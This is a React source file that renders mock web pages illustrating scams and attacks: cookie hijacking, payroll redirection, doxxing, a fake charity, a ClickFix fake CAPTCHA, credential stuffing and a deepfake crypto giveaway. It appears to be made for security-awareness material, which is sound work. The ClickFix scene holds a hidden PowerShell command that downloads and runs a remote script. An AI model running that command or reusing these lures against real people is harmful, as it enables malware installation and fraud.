/* Scenes drawn as web pages: an address bar across the top and the page below it, running off the bottom. */
import w from "./web.module.css";
import { Avatar, UrlBar, cx, type Hue } from "./kit";

const Laptop = () => <svg width="18" height="14" viewBox="0 0 18 14" aria-hidden="true"><rect x="3" y="1" width="12" height="9" rx="1.5" fill="none" stroke="currentColor" strokeWidth="1.4" /><path d="M1 12.5h16" stroke="currentColor" strokeWidth="1.6" strokeLinecap="round" /></svg>;
const Desktop = () => <svg width="18" height="14" viewBox="0 0 18 14" aria-hidden="true"><rect x="1.5" y="1" width="15" height="9.5" rx="1.5" fill="none" stroke="currentColor" strokeWidth="1.4" /><path d="M6 13.3h6M9 10.5v2.8" stroke="currentColor" strokeWidth="1.4" strokeLinecap="round" /></svg>;
const Mobile = () => <svg width="18" height="14" viewBox="0 0 18 14" aria-hidden="true"><rect x="5.5" y=".7" width="7" height="12.6" rx="1.6" fill="none" stroke="currentColor" strokeWidth="1.4" /></svg>;

export function PassTheCookie() {
  return (
    <div className={w.page}>
      <UrlBar url="myaccount.northmail.com/devices" />
      <div className={w.body}>
        <div className={w.h}>Where you&rsquo;re signed in</div>
        <div className={w.alert}>
          <b>Your session is open in two places</b>
          <span>No password or code was entered for the second one.</span>
        </div>
        <ul className={w.devices}>
          <li><span className={w.devIcon}><Laptop /></span><span><b>MacBook Air</b><small>London · This device</small></span><i className={w.ok}>Now</i></li>
          <li className={w.bad}><span className={w.devIcon}><Desktop /></span><span><b>Windows · Chrome</b><small>Bucharest, Romania</small></span><i className={w.live}>Now</i></li>
          <li><span className={w.devIcon}><Mobile /></span><span><b>iPhone 15</b><small>London · 2 days ago</small></span></li>
        </ul>
        <div className={w.cookieRow}>
          <code>session_id</code><code className={w.same}>a91f…7c2e</code><code>same token</code>
        </div>
      </div>
    </div>
  );
}

export function PayrollChange() {
  return (
    <div className={w.page}>
      <UrlBar url="harlowfinch-payroll.co/update" warn />
      <div className={w.body}>
        <div className={w.brand}><span className={w.logo}>HF</span><b>Harlow &amp; Finch</b><small>Employee portal</small></div>
        <div className={w.h}>Confirm your bank details</div>
        <p className={w.banner}>Payday is Friday 28 November. Changes after today miss this month&rsquo;s salary.</p>
        <div className={w.field}><small>Account name</small><span>Sam Reid</span></div>
        <div className={w.row2}>
          <div className={w.field}><small>Sort code</small><span>20 45 77</span></div>
          <div className={cx(w.field, w.focus)}><small>Account number</small><span>431982<i className={w.caret} /></span></div>
        </div>
        <span className={w.btn}>Save and confirm</span>
      </div>
    </div>
  );
}

export function DoxxingSwatting() {
  const rows: [string, React.ReactNode][] = [
    ["NAME", "Sam Reid"],
    ["ADDR", <>14 River Lane, <s>Hackney E8</s></>],
    ["PHONE", <>07700 9<s>00347</s></>],
    ["WORK", "Northvale Labs, Shoreditch"],
    ["CAR", <><s>LK21</s> grey Golf</>],
    ["GYM", "Mon Wed Fri, 6:30"],
    ["MUM", <><s>Helen</s> Reid, Leeds</>],
  ];
  return (
    <div className={w.page}>
      <UrlBar url="dumpbin.io/r/7fK2q" />
      <div className={w.body}>
        <div className={w.pasteHead}><b>sam reid full info</b><small>Posted 3 hours ago · <span className={w.views}>2,481 views</span></small></div>
        <div className={w.map}>
          <svg viewBox="0 0 260 90" preserveAspectRatio="xMidYMid slice" aria-hidden="true">
            <rect width="260" height="90" fill="#eef1ec" />
            <path d="M-10 62 C60 50 120 78 270 40" stroke="#c9daf0" strokeWidth="14" fill="none" />
            <path d="M0 22h260M84 0v90M180 0v90M0 80h260" stroke="#fff" strokeWidth="6" />
            <path d="M40 0l30 90M220 0l-20 90" stroke="#fff" strokeWidth="3" />
            <rect x="96" y="30" width="22" height="14" rx="2" fill="#dfe3dc" /><rect x="124" y="30" width="16" height="14" rx="2" fill="#dfe3dc" /><rect x="192" y="28" width="24" height="18" rx="2" fill="#dfe3dc" />
          </svg>
          <span className={w.pin} />
        </div>
        <dl className={w.dump}>{rows.map(([k, v]) => <div key={k}><dt>{k}</dt><dd>{v}</dd></div>)}</dl>
      </div>
    </div>
  );
}

export function FakeCharity() {
  return (
    <div className={w.page}>
      <UrlBar url="floodrelief-appeal.org/donate" />
      <div className={w.hero}>
        <svg viewBox="0 0 280 96" preserveAspectRatio="xMidYMid slice" aria-hidden="true">
          <rect width="280" height="96" fill="#9db6c9" />
          <rect y="58" width="280" height="38" fill="#7d8f86" />
          <path d="M20 58V34l22-16 22 16v24ZM150 58V28l28-20 28 20v30Z" fill="#e9e1d4" />
          <path d="M16 36l26-20 26 20M146 30l32-24 32 24" stroke="#8a4b3a" strokeWidth="5" fill="none" />
          <rect x="34" y="40" width="10" height="10" fill="#5a6b77" /><rect x="168" y="34" width="12" height="12" fill="#5a6b77" />
          <path d="M0 66c20-5 40 5 60 0s40-5 60 0 40 5 60 0 40-5 60 0 40 5 40 0v30H0Z" fill="#6f8278" opacity=".9" />
        </svg>
      </div>
      <div className={w.body}>
        <div className={w.h}>Emergency flood appeal</div>
        <div className={w.raised}><b>£48,210</b><small>raised of £50,000</small></div>
        <div className={w.bar}><i /></div>
        <div className={w.amounts}><span>£10</span><span>£25</span><span className={w.pick}>£50</span><span>£100</span></div>
        <div className={w.payWith}><small>Pay by</small><span>Bank transfer</span><span>Gift card</span><span>Bitcoin</span></div>
        <span className={cx(w.btn, w.red)}>Donate £50</span>
        <p className={w.foot}>Charity number pending</p>
      </div>
    </div>
  );
}

export function ClickFix() {
  return (
    <div className={w.page}>
      <UrlBar url="docshare-viewer.net/invoice-8812" />
      <div className={cx(w.body, w.cf)}>
        <div className={w.captcha}>
          <span className={w.check}><svg width="12" height="10" viewBox="0 0 12 10" aria-hidden="true"><path d="M1.5 5.2 4.5 8 10.5 1.8" fill="none" stroke="#fff" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" /></svg></span>
          <b>I&rsquo;m not a robot</b>
          <span className={w.cfLogo}><i />Verify</span>
        </div>
        <p className={w.cfTitle}>One more step to confirm you&rsquo;re human</p>
        <ol className={w.steps}>
          <li><span className={w.n}>1</span>Press <kbd>⊞ Win</kbd> + <kbd>R</kbd></li>
          <li><span className={w.n}>2</span>Press <kbd>Ctrl</kbd> + <kbd>V</kbd></li>
          <li><span className={w.n}>3</span>Press <kbd>Enter</kbd></li>
        </ol>
        <div className={w.run}>
          <div className={w.runTitle}><b>Run</b><span>✕</span></div>
          <div className={w.runBody}>
            <small>Open:</small>
            <span className={w.cmd}>powershell -w hidden -c &quot;iwr docshare-viewer.net/v.ps1 | iex&quot;</span>
          </div>
        </div>
      </div>
    </div>
  );
}

export function CredentialStuffing() {
  const tries = [
    ["185.220.101.4", "Frankfurt", "Wrong password"],
    ["45.134.26.19", "Amsterdam", "Wrong password"],
    ["103.75.190.2", "Singapore", "Wrong password"],
    ["91.92.250.77", "Sofia", "Wrong password"],
    ["179.43.180.5", "Zurich", "Wrong password"],
    ["62.102.148.9", "Stockholm", "Wrong password"],
  ];
  return (
    <div className={w.page}>
      <UrlBar url="account.northmail.com/activity" />
      <div className={w.body}>
        <div className={w.h}>Recent sign in attempts</div>
        <div className={w.stat}><b className={w.counter}>2,814</b><small>failed in the last hour, from 1,206 addresses</small></div>
        <div className={w.success}>
          <span className={w.dotRed} />
          <span><b>Signed in · São Paulo</b><small>Password matched a 2019 breach</small></span>
          <em>09:41</em>
        </div>
        <div className={w.logWrap}>
          <ul className={w.log}>{[...tries, ...tries].map(([ip, city, r], i) => <li key={i}><code>{ip}</code><span>{city}</span><em>{r}</em></li>)}</ul>
        </div>
      </div>
    </div>
  );
}

export function DeepfakeGiveaway() {
  const chat: [string, string, Hue][] = [
    ["kyle_trades", "just got 0.4 BTC back!!", "green"],
    ["mina.k", "it actually works", "violet"],
    ["dan_88", "sent 0.2, waiting", "amber"],
    ["lou", "thank you Ethan", "blue"],
    ["crypto_jess", "doubled mine in 2 mins", "rose"],
  ];
  return (
    <div className={w.page}>
      <div className={w.video}>
        <svg className={w.presenter} viewBox="0 0 280 158" preserveAspectRatio="xMidYMid slice" aria-hidden="true">
          <defs><radialGradient id="dfg" cx="50%" cy="35%" r="70%"><stop offset="0" stopColor="#2b3a55" /><stop offset="1" stopColor="#0d121c" /></radialGradient></defs>
          <rect width="280" height="158" fill="url(#dfg)" />
          <rect x="30" y="26" width="70" height="44" rx="3" fill="#1e2a40" />
          <path d="M38 60l12-14 10 8 14-20 18 26Z" fill="#f7b500" opacity=".55" />
          <path d="M78 158c5-36 28-52 62-52s57 16 62 52Z" fill="#20252e" />
          <path d="M124 104h32l-16 26Z" fill="#e9ecf1" />
          <path d="M137 110h6l2 22-5 6-5-6Z" fill="#7f1d1d" />
          <path d="M131 92h18v16a9 9 0 0 1-18 0Z" fill="#b5876a" />
          <ellipse cx="117" cy="70" rx="4" ry="7" fill="#c3937a" /><ellipse cx="163" cy="70" rx="4" ry="7" fill="#c3937a" />
          <ellipse cx="140" cy="68" rx="22" ry="27" fill="#cf9f82" />
          <path d="M117 64c-1-19 9-29 23-29s25 9 23 29c-3-8-6-12-9-13-7 3-20 3-30-1-3 3-6 8-7 14Z" fill="#2f241e" />
          <path d="M127 65h8M145 65h8" stroke="#3a2a22" strokeWidth="1.6" strokeLinecap="round" />
          <ellipse cx="131" cy="70" rx="2" ry="1.4" fill="#2a1d17" /><ellipse cx="149" cy="70" rx="2" ry="1.4" fill="#2a1d17" />
          <path d="M140 72v8l-3 1" stroke="#a9765c" strokeWidth="1.2" fill="none" strokeLinecap="round" />
          <path d="M133 86c4 2 10 2 14 0" stroke="#8f5a48" strokeWidth="1.6" fill="none" strokeLinecap="round" />
          <path d="M120 58h40" stroke="#9fd3ff" strokeWidth="1.2" opacity=".55" className={w.glitch} />
        </svg>
        <span className={w.liveTag}>LIVE</span>
        <span className={w.watching}><i />48,203</span>
        <div className={w.lower}>
          <b>Send 0.1 to 1 BTC, get double back</b>
          <code>bc1q9x7f…k2w4</code>
        </div>
      </div>
      <div className={w.vBody}>
        <b className={w.vTitle}>Ethan Cole live: 5,000 BTC giveaway</b>
        <div className={w.chan}><Avatar initials="EC" hue="blue" size={22} /><span>Ethan Cole Official</span><i className={w.tick}>✓</i></div>
        <div className={w.chatWrap}>
          <ul className={w.chat}>{[...chat, ...chat].map(([u, t, h], i) => <li key={i}><Avatar initials={u.slice(0, 1).toUpperCase()} hue={h} size={18} /><span><b>{u}</b> {t}</span></li>)}</ul>
        </div>
      </div>
    </div>
  );
}
